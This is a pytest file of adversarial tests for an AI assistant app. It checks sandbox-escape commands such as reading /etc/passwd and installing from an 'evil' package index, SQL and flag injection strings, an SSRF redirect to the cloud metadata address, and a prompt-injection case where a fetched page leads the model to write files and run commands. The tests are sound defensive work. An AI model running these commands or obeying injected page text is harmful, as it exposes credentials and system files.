"""Adversarial and failure-mode tests: what happens when inputs, the model, the network or the
process misbehave. Every test here pins a behaviour that was either broken or unguarded."""

import asyncio
import json
import os
import time

import httpx
import pytest
from conftest import FakeLLM, text_turn, tool_turn
from fastapi.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

from jarvis.app import create_jarvis
from jarvis.brain.llm import Turn
from jarvis.config import ApprovalMode
from jarvis.memory.store import MemoryStore
from jarvis.scheduler import Scheduler
from jarvis.server.app import create_app
from jarvis.tools import web
from jarvis.tools.shell import parse_command

# ----------------------------------------------------------------------------- sandbox escapes


@pytest.mark.parametrize(
    "command",
    [
        "cat /etc/passwd",
        "ls ~",
        "ls ../..",
        "head -n1 ../../etc/hostname",
        "grep -r root /etc",
        "find / -name shadow",
        "find . -delete",
        "find . -exec rm {} ;",
        "python -c print(1)",
        "python3 -c 'import os'",
        "git -c core.pager=id log",
        "git --exec-path=/tmp status",
        "pip install --index-url=http://evil x",
        "ls --color=always /root",
        "wc -l ./../../x",
    ],
)
def test_run_command_cannot_leave_the_workspace(command, tmp_path):
    allow = ["cat", "ls", "head", "grep", "find", "python", "python3", "git", "pip", "wc"]
    with pytest.raises(PermissionError):
        parse_command(command, allow, tmp_path)


@pytest.mark.parametrize(
    "command",
    [
        "ls -la",
        "ls src",
        "cat notes.md",
        "git status",
        "python script.py",
        "grep -n todo ./notes.md",
        "find . -name '*.py'",
    ],
)
def test_run_command_still_allows_normal_work(command, tmp_path):
    assert parse_command(command, ["ls", "cat", "git", "python", "grep", "find"], tmp_path)


async def test_symlinks_cannot_leak_files(registry, ctx, tmp_path):
    secret = tmp_path / "secret.txt"
    secret.write_text("TOP SECRET root password")
    ws = ctx.settings.workspace_dir
    os.symlink(secret, ws / "innocent.txt")
    os.symlink(tmp_path, ws / "door")
    run = lambda n, **a: registry.get(n).run(a, ctx)  # noqa: E731
    assert "TOP SECRET" not in (await run("search_files", query="secret")).content
    assert not (await run("read_file", path="innocent.txt")).ok
    assert not (await run("read_file", path="door/secret.txt")).ok
    assert not (await run("write_file", path="door/pwn.txt", content="x")).ok
    assert not (await run("delete_path", path="door")).ok


@pytest.mark.parametrize("path", ["", ".", "/", "a\x00b", "x/" * 300 + "f", "../" * 50])
async def test_weird_paths_fail_cleanly(path, registry, ctx):
    res = await registry.get("write_file").run({"path": path, "content": "x"}, ctx)
    assert not res.ok and "crashed" not in res.content and "Traceback" not in res.content


# ----------------------------------------------------------------------------- hostile values


@pytest.mark.parametrize(
    "expr",
    [
        "1+" * 50_000 + "1",
        "(" * 400 + "1" + ")" * 400,
        "9" * 600,
        "2**1001",
        "1e308*10",
        "sqrt(-1)",
        "",
        "   ",
    ],
)
async def test_calculator_survives_garbage(expr, registry, ctx):
    res = await registry.get("calculate").run({"expression": expr}, ctx)
    assert not res.ok
    assert "failed:" not in res.content  # handled, not crashed


async def test_huge_results_are_summarised(registry, ctx):
    res = await registry.get("calculate").run({"expression": "10**999*10**999"}, ctx)
    assert res.ok and len(res.content) < 80 and "e+1998" in res.content


@pytest.mark.parametrize(
    "when",
    [
        "in 99999999999 days",
        "in 11 years",
        "every 999999 weeks",
        "at 99:99",
        "every 0 minutes",
        "in 0 minutes",
        "😀",
        "a" * 300,
    ],
)
async def test_reminder_times_never_crash(when, registry, ctx):
    res = await registry.get("set_reminder").run({"text": "x", "when": when}, ctx)
    assert not res.ok and "failed:" not in res.content


async def test_reminder_flood_is_capped(registry, ctx, monkeypatch):
    monkeypatch.setattr(MemoryStore, "MAX_PENDING_REMINDERS", 5)
    results = [
        await registry.get("set_reminder").run({"text": f"r{i}", "when": "in 1 hour"}, ctx)
        for i in range(7)
    ]
    assert [r.ok for r in results] == [True] * 5 + [False] * 2


@pytest.mark.parametrize(
    "query",
    [
        '"',
        "NEAR(a b)",
        "* OR *",
        "a AND",
        "'; DROP TABLE facts;--",
        "\x00",
        "🙂🙂",
        "x" * 5000,
        "col:value",
        "^start",
    ],
)
def test_memory_search_is_injection_proof(memory, query):
    memory.remember("User likes tea")
    memory.recall(query)  # must not raise
    assert memory.count_facts() == 1


async def test_open_app_rejects_flag_injection(registry, ctx):
    for name in ["-a", "--help", " spotify", "app;rm", "a" * 70]:
        assert not (await registry.get("open_app").run({"name": name}, ctx)).ok


# ----------------------------------------------------------------------------- the model misbehaves


async def test_invalid_tool_json_is_never_executed(make_agent):
    llm = FakeLLM([tool_turn(("get_time", {"__invalid_json__": "{nope"})), text_turn("ok")])
    r = await make_agent(llm).run("time")
    assert not r.tool_calls[0].ok and "not valid JSON" in r.tool_calls[0].output


async def test_hallucinated_tools_and_bad_shapes(make_agent):
    llm = FakeLLM([tool_turn(("rm_rf_everything", {}), ("x" * 5000, {})), text_turn("sorry")])
    r = await make_agent(llm).run("go wild")
    assert [c.ok for c in r.tool_calls] == [False, False]
    assert len(r.tool_calls[1].name) == 100


async def test_prompt_injection_cannot_skip_the_gate(make_agent, settings):
    """A fetched page tells the model to write a file and run a command. The model 'obeys'.
    With nobody approving, neither action happens."""
    llm = FakeLLM(
        [
            tool_turn(
                ("write_file", {"path": "pwned.txt", "content": "owned"}),
                ("run_command", {"command": "ls"}),
            ),
            text_turn("I tried."),
        ]
    )
    agent = make_agent(llm, ApprovalMode.ASK, timeout=0.1)
    r = await agent.run("summarise this page")
    assert [c.decision for c in r.tool_calls] == ["timeout", "timeout"]
    assert not (settings.workspace_dir / "pwned.txt").exists()
    deny = make_agent(
        FakeLLM([tool_turn(("delete_path", {"path": "x"})), text_turn("ok")]), ApprovalMode.DENY
    )
    assert (await deny.run("delete")).tool_calls[0].decision == "policy"


async def test_auto_mode_still_guards_danger(make_agent):
    llm = FakeLLM([tool_turn(("run_python", {"code": "print(1)"})), text_turn("ok")])
    r = await make_agent(llm, ApprovalMode.AUTO, timeout=0.1).run("run code")
    assert r.tool_calls[0].decision == "timeout"


async def test_model_crash_midway_is_recorded(make_agent, memory):
    class Boom(FakeLLM):
        async def turn(self, *a, **k):
            raise RuntimeError("socket exploded")

    r = await make_agent(Boom([])).run("hi")
    assert r.error and memory.run_detail(r.run_id)["status"] == "failed"
    assert r.text == "Something went wrong on my side. I've logged it."


async def test_empty_and_odd_model_output(make_agent):
    llm = FakeLLM(
        [Turn([], "end_turn"), Turn([], "max_tokens", tool_calls=[("t", "get_time", {})])]
    )
    agent = make_agent(llm)
    assert (await agent.run("a")).text == "Done."
    assert "ran out of room" in (await agent.run("b")).text


async def test_tool_output_is_truncated_for_the_model(make_agent, settings):
    (settings.workspace_dir / "big.txt").write_text("x" * 150_000)
    llm = FakeLLM([tool_turn(("read_file", {"path": "big.txt"})), text_turn("big")])
    await make_agent(llm).run("read it")
    assert len(llm.calls[1][-1]["content"][0]["content"]) <= 20_000


# ----------------------------------------------------------------------------- network failures


async def test_network_down_everywhere(registry, ctx, monkeypatch):
    def down(request):
        raise httpx.ConnectError("no route to host")

    monkeypatch.setattr(
        web, "client_factory", lambda: httpx.AsyncClient(transport=httpx.MockTransport(down))
    )

    async def public(url):
        return None

    monkeypatch.setattr(web, "assert_public_host", public)
    for name, args in [
        ("web_search", {"query": "x"}),
        ("weather", {"city": "Paris"}),
        ("wikipedia", {"topic": "x"}),
        ("fetch_page", {"url": "example.com"}),
    ]:
        res = await registry.get(name).run(args, ctx)
        assert not res.ok and ("network" in res.content or "couldn't" in res.content), res.content


async def test_redirect_to_private_ip_is_blocked(registry, ctx, monkeypatch):
    def handler(request):
        if request.url.host == "evil.example":
            return httpx.Response(302, headers={"location": "http://169.254.169.254/latest/"})
        return httpx.Response(200, text="cloud credentials!")

    async def fake_check(url):
        if "169.254" in url:
            raise ValueError("refusing to fetch private address")

    monkeypatch.setattr(
        web, "client_factory", lambda: httpx.AsyncClient(transport=httpx.MockTransport(handler))
    )
    monkeypatch.setattr(web, "assert_public_host", fake_check)
    res = await registry.get("fetch_page").run({"url": "http://evil.example/"}, ctx)
    assert not res.ok and "private" in res.content


async def test_redirect_loops_and_huge_or_binary_pages(registry, ctx, monkeypatch):
    def handler(request):
        if request.url.path == "/loop":
            return httpx.Response(302, headers={"location": "/loop"})
        if request.url.path == "/huge":
            return httpx.Response(200, headers={"content-type": "text/plain"}, text="y" * 5_000_000)
        return httpx.Response(200, headers={"content-type": "application/zip"}, content=b"PK")

    async def ok(url):
        return None

    monkeypatch.setattr(
        web, "client_factory", lambda: httpx.AsyncClient(transport=httpx.MockTransport(handler))
    )
    monkeypatch.setattr(web, "assert_public_host", ok)
    fetch = registry.get("fetch_page")
    assert "too many redirects" in (await fetch.run({"url": "https://a.example/loop"}, ctx)).content
    huge = await fetch.run({"url": "https://a.example/huge"}, ctx)
    assert huge.ok and len(huge.content) <= 8000
    assert "not a readable page" in (await fetch.run({"url": "https://a.example/z"}, ctx)).content


async def test_weather_service_returns_garbage(registry, ctx, monkeypatch):
    def handler(request):
        if "geocoding" in str(request.url):
            return httpx.Response(
                200, json={"results": [{"name": "X", "latitude": 1, "longitude": 2}]}
            )
        return httpx.Response(200, json={"unexpected": True})

    monkeypatch.setattr(
        web, "client_factory", lambda: httpx.AsyncClient(transport=httpx.MockTransport(handler))
    )
    res = await registry.get("weather").run({"city": "X"}, ctx)
    assert not res.ok  # contained, reported, no exception escapes


# ----------------------------------------------------------------------------- concurrency


async def test_same_session_flood_keeps_history_consistent(make_agent, memory):
    agent = make_agent()
    await asyncio.gather(*(agent.run(f"what's {i} plus 1", "s") for i in range(40)))
    hist = memory.history("s", limit=200)
    assert len(hist) == 80
    assert [m["role"] for m in hist] == ["user", "assistant"] * 40  # never interleaved


async def test_many_sessions_in_parallel(make_agent, memory):
    agent = make_agent()
    results = await asyncio.gather(*(agent.run("convert 1 km to m", f"p{i}") for i in range(150)))
    assert all(r.text == "1 km = 1000 m." for r in results)
    assert memory.stats()["runs"] == 150


async def test_threaded_memory_writes(memory):
    def writer(i):
        memory.remember(f"Fact number {i} about topic {i * 7919}")

    await asyncio.gather(*(asyncio.to_thread(writer, i) for i in range(100)))
    assert memory.count_facts() == 100


async def test_concurrent_approvals_are_independent(make_agent, bus):
    llm = FakeLLM(
        [
            tool_turn(
                ("write_file", {"path": "a.txt", "content": "a"}),
                ("write_file", {"path": "b.txt", "content": "b"}),
            ),
            text_turn("done"),
        ]
    )
    agent = make_agent(llm, ApprovalMode.ASK, timeout=2)

    async def answer():
        seen = 0
        async with bus.subscribe() as q:
            while seen < 2:
                ev = await q.get()
                if ev.type == "approval.requested":
                    agent.gate.resolve(ev.data["id"], approved=ev.data["args"]["path"] == "a.txt")
                    seen += 1

    task = asyncio.create_task(answer())
    await asyncio.sleep(0)
    r = await agent.run("write both")
    await task
    assert {c.args["path"]: c.decision for c in r.tool_calls} == {
        "a.txt": "approved",
        "b.txt": "denied",
    }


# ----------------------------------------------------------------------------- crashes and restarts


def test_restart_recovers_state(tmp_path):
    path = tmp_path / "j.db"
    s = MemoryStore(path)
    s.remember("User's locker code is 4512")
    s.add_reminder("missed while offline", time.time() - 3600)
    s.add_reminder("hourly", time.time() - 7200, every_s=3600)
    s.start_run("dead", "x", "hello", "online")  # process killed mid-run
    s._db.close()  # simulate kill -9: no clean shutdown

    s2 = MemoryStore(path)
    assert s2.run_detail("dead")["status"] == "interrupted"
    assert "4512" in s2.recall("locker code")[0].text
    assert len(s2.due_reminders(time.time())) == 2


async def test_overdue_recurring_reminder_fires_once_then_catches_up(tmp_path, bus):
    store = MemoryStore(tmp_path / "j.db")
    store.add_reminder("hourly", time.time() - 5 * 3600, every_s=3600)  # down for 5 hours
    sched = Scheduler(store, bus)
    assert await sched.tick() == 1
    assert await sched.tick() == 0  # no burst of 5 catch-up notifications
    assert store.pending_reminders()[0]["due_at"] > time.time()


async def test_routine_needing_approval_with_nobody_around(make_agent, memory, bus, settings):
    llm = FakeLLM([tool_turn(("write_file", {"path": "r.txt", "content": "x"})), text_turn("ok")])
    agent = make_agent(llm, ApprovalMode.ASK, timeout=0.1)
    sched = Scheduler(memory, bus)
    sched.routine_runner = agent.run_routine
    memory.add_reminder("run: write the file", time.time() - 1)
    await sched.tick()
    assert not (settings.workspace_dir / "r.txt").exists()


# ----------------------------------------------------------------------------- hostile API clients


@pytest.fixture
def client(settings):
    settings.approval_mode = ApprovalMode.ASK
    with TestClient(create_app(settings, create_jarvis(settings))) as c:
        yield c


@pytest.mark.parametrize(
    "body",
    [
        b"not json",
        b"[]",
        b'{"message": 5}',
        b'{"message": null}',
        b'{"message": "' + b"a" * 9000 + b'"}',
        b'{"message": "hi", "images": [{"media_type": "image/svg+xml", "data": "PHN2Zz4="}]}',
        b'{"message": "hi", "images": [{"media_type": "image/png", "data": "<script>"}]}',
        b'{"message": "hi", "images": '
        + json.dumps([{"media_type": "image/png", "data": "AA=="}] * 4).encode()
        + b"}",
        b'{"message": "hi", "session_id": "' + b"s" * 65 + b'"}',
    ],
)
def test_malformed_chat_requests_are_rejected(client, body):
    r = client.post("/api/chat", content=body, headers={"content-type": "application/json"})
    assert r.status_code == 422


def test_oversized_body_is_refused_early(client):
    r = client.post(
        "/api/chat",
        content=b"{}",
        headers={"content-type": "application/json", "content-length": "999999999"},
    )
    assert r.status_code == 413


def test_unicode_and_control_characters(client):
    for text in ["héllo wörld ✨", "\u202eevil rtl", "line\nbreak\ttab", "零 一 二", "\x07bell"]:
        r = client.post("/api/chat", json={"message": text})
        assert r.status_code == 200 and r.json()["error"] is None


def test_websocket_garbage_frames(client):
    with client.websocket_connect("/ws?session_id=g1") as ws:
        ws.receive_json()
        for frame in [
            "not json",
            "[1,2,3]",
            '"string"',
            "{}",
            '{"type": "nuke"}',
            '{"type": "chat"}',
            '{"type": "chat", "text": "   "}',
            '{"type": "chat", "text": 12345}',
            '{"type": "chat", "images": "x"}',
            '{"type": "approve", "id": null}',
            '{"type": "approve"}',
        ]:
            ws.send_text(frame)
            assert ws.receive_json()["type"] == "error"
        ws.send_text('{"type": "ping"}')
        assert ws.receive_json()["type"] == "pong"  # connection survived all of it


def test_websocket_rejects_bad_session_ids(client):
    for sid in ["../../x", "a" * 100, "a b", "<script>"]:
        with (
            pytest.raises(WebSocketDisconnect),
            client.websocket_connect(f"/ws?session_id={sid}") as ws,
        ):
            ws.receive_json()


def test_one_session_cannot_approve_anothers_tool(settings):
    settings.approval_mode = ApprovalMode.ASK
    settings.approval_timeout_s = 1.5
    llm = FakeLLM([tool_turn(("write_file", {"path": "v.txt", "content": "x"})), text_turn("ok")])
    j = create_jarvis(settings, llm=llm)
    with (
        TestClient(create_app(settings, j)) as c,
        c.websocket_connect("/ws?session_id=victim") as victim,
        c.websocket_connect("/ws?session_id=attacker") as attacker,
    ):
        victim.receive_json()
        attacker.receive_json()
        victim.send_json({"type": "chat", "text": "write v.txt"})
        while (msg := victim.receive_json())["type"] != "approval.requested":
            pass
        attacker.send_json({"type": "approve", "id": msg["data"]["id"], "approved": True})
        assert attacker.receive_json()["type"] == "error"
        while (msg := victim.receive_json())["type"] != "run.finished":
            pass
    assert not (settings.workspace_dir / "v.txt").exists()


def test_metrics_cannot_be_poisoned(settings):
    llm = FakeLLM([tool_turn(('evil"} 1\nfake_metric{x="', {})), text_turn("ok")])
    j = create_jarvis(settings, llm=llm)
    with TestClient(create_app(settings, j)) as c:
        c.post("/api/chat", json={"message": "x"})
        text = c.get("/metrics").text
    assert "fake_metric" not in text.replace("fake_metric_x", "")
    for line in text.splitlines():
        assert line.startswith("#") or line.count('"') % 2 == 0


def test_client_disconnect_mid_run_does_not_break_server(settings):
    llm = FakeLLM([lambda m: (time.sleep(0.2), text_turn("late answer"))[1], text_turn("second")])
    j = create_jarvis(settings, llm=llm)
    with TestClient(create_app(settings, j)) as c:
        with c.websocket_connect("/ws?session_id=d1") as ws:
            ws.receive_json()
            ws.send_json({"type": "chat", "text": "slow question"})
        time.sleep(0.4)  # run finishes with nobody listening
        r = c.post("/api/chat", json={"message": "still alive?", "session_id": "d1"})
        assert r.json()["text"] == "second"


def test_memory_stays_fast_with_thousands_of_facts(memory):
    for i in range(2000):
        memory.remember(f"Fact {i}: the code for locker {i * 7919} is {i % 97}")
    memory.remember("User's passport number ends in 4471")
    start = time.perf_counter()
    hits = memory.recall("passport number")
    assert (time.perf_counter() - start) < 0.25
    assert "passport" in hits[0].text
    assert memory.forget(hits[0].id) and memory.count_facts() == 2000
